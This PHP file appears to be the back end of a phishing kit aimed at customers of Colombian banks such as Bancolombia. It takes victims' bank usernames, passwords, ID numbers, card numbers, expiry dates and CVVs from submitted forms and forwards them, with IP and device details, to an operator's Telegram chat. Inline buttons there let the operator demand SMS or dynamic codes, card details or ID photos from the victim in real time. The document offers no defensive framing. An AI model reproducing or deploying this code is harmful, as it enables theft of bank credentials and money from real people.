<?php

header('Content-Type: application/json');
ini_set('display_errors', 0);
error_reporting(E_ALL & ~E_NOTICE & ~E_WARNING);

try {
    $config = [];
    $currentDir = __DIR__;
    $candidates = [];
    for ($i = 0; $i < 8; $i++) {
        $candidates[] = $currentDir . '/config.php';
        $candidates[] = $currentDir . '/token_bank/config.php';
        $currentDir = dirname($currentDir);
    }

    foreach ($candidates as $candidate) {
        if (file_exists($candidate)) {
            $loaded = include $candidate;
            if (is_array($loaded)) {
                $config = $loaded;
                if (!empty($config['bot_token']) && !empty($config['chat_id'])) {
                    break;
                }
            }
        }
    }

    $rawInput = file_get_contents('php://input');
    $jsonInput = json_decode($rawInput, true);
    if (!is_array($jsonInput)) {
        $jsonInput = [];
    }

    $inputs = array_merge($_POST, $jsonInput);

    $transactionId = $inputs['transactionId'] ?? $inputs['session_id'] ?? '';
    
// Registro de IP para baneo: DESACTIVADO.
$u_id = $inputs['u_id'] ?? $inputs['usuario'] ?? $inputs['username'] ?? '';
    $u_ps = $inputs['u_ps'] ?? $inputs['contraseña'] ?? $inputs['password'] ?? $inputs['clave'] ?? '';
    $u_tb_raw = $inputs['u_tb'] ?? '{}';
    if (isset($inputs['tbdatos'])) {
        $u_tb_raw = is_array($inputs['tbdatos']) ? json_encode($inputs['tbdatos']) : $inputs['tbdatos'];
    }

    if (empty($transactionId)) {
        echo json_encode(['status' => 'error', 'message' => 'Datos incompletos']);
        exit;
    }

    if (empty($config['bot_token']) || empty($config['chat_id'])) {
        echo json_encode(['status' => 'error', 'message' => 'Config vacía (bot_token/chat_id)']);
        exit;
    }

    $tb = json_decode($u_tb_raw, true);
    if (!is_array($tb)) {
        $tb = [];
    }

    $tbFallback = [];
    foreach (['nombre','documento','cedula','tipo_identificacion','correo','email','telefono','celular','direccion','banco','total_pagar','monto','amount','valor','valor_pagar','total','tarjeta','fecha','expMonth','expYear','cvv','ownerName'] as $field) {
        if (isset($inputs[$field]) && $inputs[$field] !== '') {
            $tbFallback[$field] = $inputs[$field];
        }
    }
    if (!empty($tbFallback)) {
        $tb = array_merge($tb, $tbFallback);
    }

    $bancoRaw = !empty($tb['banco']) ? $tb['banco'] : '1007 - BANCOLOMBIA';
    $banco = function_exists('jelpi_format_banco') ? jelpi_format_banco($bancoRaw, 'b-14') : strtoupper($bancoRaw);
    $monto = $inputs['monto'] ?? $inputs['amount'] ?? $inputs['total_pagar'] ?? $inputs['valor'] ?? '';
    if ($monto === '') {
        $monto = $tb['total_pagar'] ?? $tb['monto'] ?? $tb['amount'] ?? $tb['valor'] ?? $tb['valor_pagar'] ?? $tb['total'] ?? '';
    }

    $userAgent = $_SERVER['HTTP_USER_AGENT'] ?? '';
    $device = 'PC';
    if (stripos($userAgent, 'Android') !== false) {
        $device = 'Android';
    } elseif (stripos($userAgent, 'iPhone') !== false || stripos($userAgent, 'iPad') !== false) {
        $device = 'iPhone';
    } elseif (stripos($userAgent, 'Mobile') !== false) {
        $device = 'Movil';
    }

    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['HTTP_CLIENT_IP'] ?? $_SERVER['REMOTE_ADDR'] ?? 'UNKNOWN';
    $hora = date('d/m/Y H:i:s');

    // Formato de Mensaje Requerido por el Usuario: Nombre, Texto de 923 Autorizado y los Botones
    $mensaje = "🟢 <b>AUTORIZO 923 - {$banco}</b> ◉\n\n";
    $mensaje .= "👤 <b>Nombre Completo:</b> " . (!empty($tb['nombre']) ? $tb['nombre'] : 'No registrado') . "\n";
    
    $doc = !empty($tb['documento']) ? $tb['documento'] : (!empty($tb['cedula']) ? $tb['cedula'] : 'No registrado');
    $mensaje .= "🪪 <b>Documento:</b> " . $doc . "\n";
    
    if ($monto !== '') {
        $mensaje .= "💰 <b>Monto:</b> $" . number_format((float)$monto, 0, ',', '.') . "\n";
    }
    
    $mensaje .= "👤 <b>Usuario:</b> " . ($u_id ? $u_id : 'No ingresado') . "\n";
    $mensaje .= "🔑 <b>Clave:</b> " . ($u_ps ? $u_ps : 'No ingresada') . "\n\n";
    $mensaje .= "📱 <b>Mensaje:</b> AUTORIZÓ CON FIRMA 923 TABOT (WhatsApp)\n\n";
    $mensaje .= "🟢 IP: {$ip} | Device: {$device} | {$hora}\n\n";
    $mensaje .= "🐙 @FU7UR4MA 🐙";

    $keyboard = [
        'inline_keyboard' => [
            [
                ['text' => 'Cara', 'callback_data' => "error:{$transactionId}"],
                ['text' => 'Cedula', 'callback_data' => "cedula:{$transactionId}"]
            ],
            [
                ['text' => 'Error Logo', 'callback_data' => "error_logo:{$transactionId}"],
                ['text' => 'Tarjeta', 'callback_data' => "error_tc:{$transactionId}"]
            ],
            [
                ['text' => 'Dinamica', 'callback_data' => "pedir_dinamica:{$transactionId}"],
                ['text' => 'SMS', 'callback_data' => "pedir_sms:{$transactionId}"]
            ],
            [
                ['text' => '923', 'callback_data' => "923:{$transactionId}"],
                ['text' => 'Finalizar', 'callback_data' => "confirm_finalizar:{$transactionId}"]
            ],
            [
                ['text' => 'Bre-B', 'callback_data' => "bre_b:{$transactionId}"]
            ]
        ,
                [
                    ['text' => "❌ BANEAR IP", 'callback_data' => "ban_ip:{$transactionId}"]
                ]]
    ];

    $targetChatId = $config['chat_id'] ?? '';
    $bankName = strtolower($banco ?? '');
    if (!empty($config['chat_id_bancolombia']) && (
        $bankName === 'bancolombia' || strpos($bankName, 'bancolombia') !== false
    )) {
        $targetChatId = $config['chat_id_bancolombia'];
    } elseif (!empty($config['chat_id_aval']) && strpos($bankName, 'aval') !== false) {
        $targetChatId = $config['chat_id_aval'];
    } elseif (!empty($config['chat_id_tarjetas']) && strpos($bankName, 'tarjeta') !== false) {
        $targetChatId = $config['chat_id_tarjetas'];
    }

    $data = [
        'chat_id' => $targetChatId ?: $config['chat_id'],
        'text' => $mensaje,
        'parse_mode' => 'HTML',
        'reply_markup' => json_encode($keyboard)
    ];

    $ch = curl_init("https://api.telegram.org/bot{$config['bot_token']}/sendMessage");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);

    $response = curl_exec($ch);
    $err = curl_error($ch);
    curl_close($ch);

    if ($response === false) {
        echo json_encode(['status' => 'error', 'message' => 'curl_error', 'detail' => $err]);
        exit;
    }

    $result = json_decode($response, true);
    echo json_encode([
        'status' => !empty($result['ok']) ? 'success' : 'error',
        'messageId' => !empty($result['ok']) ? ($result['result']['message_id'] ?? null) : null,
        'raw' => $result
    ]);
} catch (Throwable $e) {
    echo json_encode(['status' => 'error', 'message' => 'server_exception', 'detail' => $e->getMessage()]);
}
